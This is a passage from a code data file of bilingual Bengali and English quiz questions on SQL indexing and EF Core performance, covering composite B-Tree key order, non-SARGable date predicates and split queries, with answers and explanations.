          { bn: "`WHERE Status = 'Paid'` (প্রথম কলাম `TenantId` ছাড়া)", en: "`WHERE Status = 'Paid'` (omitting `TenantId`)" },
        ],
        correctIndex: 1,
        explanation: {
          bn: "কম্পোজিট B-Tree ইনডেক্স বাম দিক থেকে সর্টেড থাকে—তাই `TenantId` বা `(TenantId, Status)` দিয়ে সিক করা যায়, কিন্তু `TenantId` বাদ দিয়ে শুধু মাঝের বা শেষের কলামে সিক করা যায় না।",
          en: "Composite B-Tree keys are ordered left-to-right, so seeks must include the leading column `TenantId` (optionally followed by `Status`, then `CreatedAt`).",
        },
      },
      {
        id: "ef-q4",
        question: {
          bn: "কেন `WHERE YEAR(CreatedAt) = 2026` লেখার ফলে `CreatedAt` ইনডেক্স থাকা সত্ত্বেও Full Table Scan হয়?",
          en: "Why does `WHERE YEAR(CreatedAt) = 2026` trigger a Full Table Scan even when `CreatedAt` is indexed?",
        },
        options: [
          { bn: "এটি নন-SARGable—ইনডেক্স করা কলামে ফাংশন বসানোয় অপটিমাইজার B-Tree সিক না করে প্রতিটি রো-তে `YEAR()` হিসাব করতে বাধ্য হয়", en: "It is non-SARGable—wrapping the indexed column in a function prevents B-Tree seeks and forces evaluating `YEAR()` per row" },
          { bn: "SQL-এ `2026` সংখ্যাটি অবৈধ", en: "`2026` is an invalid integer literal in SQL" },
          { bn: "B-Tree ইনডেক্স ডেট কলামে কাজ করে না", en: "B-Tree indexes do not support date columns" },
        ],
        correctIndex: 0,
        explanation: {
          bn: "সমাধান হলো কলামকে মুক্ত রেখে SARGable রেঞ্জ লেখা: `CreatedAt >= '2026-01-01' AND CreatedAt < '2027-01-01'`।",
          en: "Rewrite it as a SARGable half-open range (`CreatedAt >= '2026-01-01' AND CreatedAt < '2027-01-01'`) so the engine performs an `O(log N)` Index Seek.",
        },
      },
      {
        id: "ef-q5",
        question: {
          bn: "একটি অর্ডারের সাথে `Items` ও `Payments` দুটি আলাদা 1-to-Many কালেকশন `.Include()` করলে রো সংখ্যা ভয়ংকরভাবে বেড়ে গেলে EF Core-এ কী সমাধান দেবে?",
          en: "When `.Include(o => o.Items).Include(o => o.Payments)` causes massive duplicate rows (Cartesian Explosion), which EF Core method fixes it?",
        },
        options: [
          { bn: "`.AsSplitQuery()` (অথবা আলাদা প্রোজেকশন কুয়েরি)", en: "`.AsSplitQuery()` (or separate projected queries)" },
          { bn: "`.AsTracking()` চালু করা", en: "Enabling `.AsTracking()`" },
          { bn: "ইনডেক্স ডিলিট করে দেওয়া", en: "Dropping the primary key index" },
        ],
        correctIndex: 0,
        explanation: {
          bn: "`.AsSplitQuery()` একক বিশাল `JOIN`-এর বদলে প্রতিটি কালেকশনের জন্য আলাদা ছোট SQL কুয়েরি চালিয়ে কার্তেসীয় বিস্ফোরণ বন্ধ করে।",
          en: "`.AsSplitQuery()` splits sibling collection includes into separate lean SQL queries, preventing `M * K` row multiplication.",
        },
      },
    ],
  },
};
